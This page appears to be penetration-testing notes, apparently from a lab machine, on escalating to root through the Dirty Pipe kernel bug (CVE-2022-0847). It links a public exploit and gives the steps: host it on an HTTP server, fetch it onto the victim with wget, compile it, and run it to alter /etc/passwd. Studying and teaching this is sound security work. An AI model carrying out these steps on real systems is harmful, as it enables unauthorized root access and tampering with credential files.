---
title: "Dirty Pipe Kernel Vulnerability | Linux Privilege Escalation"
description: >-
  Linux privilege escalation technique notes with practical enumeration, exploitation examples, and validation.
icon: linux
layout:
  title:
    visible: true
---

# Dirty Pipe

## What It Is

This page documents a Linux privilege escalation technique with practical validation steps and exploitation examples. This specific page focuses on **Dirty Pipe** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
id
uname -a
```

## Examples

{% hint style="info" %}
**Dirty Pipe** (CVE-2022-0847) is a Linux kernel bug that allows a local unprivileged user to modify system files at runtime, including protected files such as **/etc/passwd**. This vulnerability exploits a flaw in kernel pipe handling, allowing a process to modify a file while being used by another process, including read-only files or files written by privileged users.
{% endhint %}

## Dirty Pipe Exploitation

{% embed url="https://github.com/Arinerron/CVE-2022-0847-DirtyPipe-Exploit" %}

Check whether the machine is vulnerable to Dirty Pipe, a bug that can modify system files at runtime. We found **gcc**, a C compiler, available at `/usr/bin/gcc`.

```bash
which gcc
/usr/bin/gcc
```

Use **Python3** to transfer the exploit from the local machine to the target. Start an HTTP server locally to host it:

```bash
python3 -m http.server
```

On the victim machine, we downloaded the exploit:

```bash
wget http://10.10.14.4/exploit.c
```

<figure><img src="../.gitbook/assets/image (1027).png" alt=""><figcaption></figcaption></figure>

Once the exploit was recovered, we compiled the C file with **gcc**:

```bash
gcc exploit.c -o exploit
```

{% hint style="info" %}
The exploit modifies the `/etc/passwd` file by injecting a password hash, and adds a `aaron` user with a specific password, all to allow privilege escalation.
{% endhint %}

<figure><img src="../.gitbook/assets/{05D94990-84EC-461B-BE38-3349B04D7B5F}.png" alt=""><figcaption></figcaption></figure>

Finally, just run the script:

```bash
./exploit
```

This gives **`root`** access on the machine.

<figure><img src="../.gitbook/assets/image (1028).png" alt=""><figcaption></figcaption></figure>
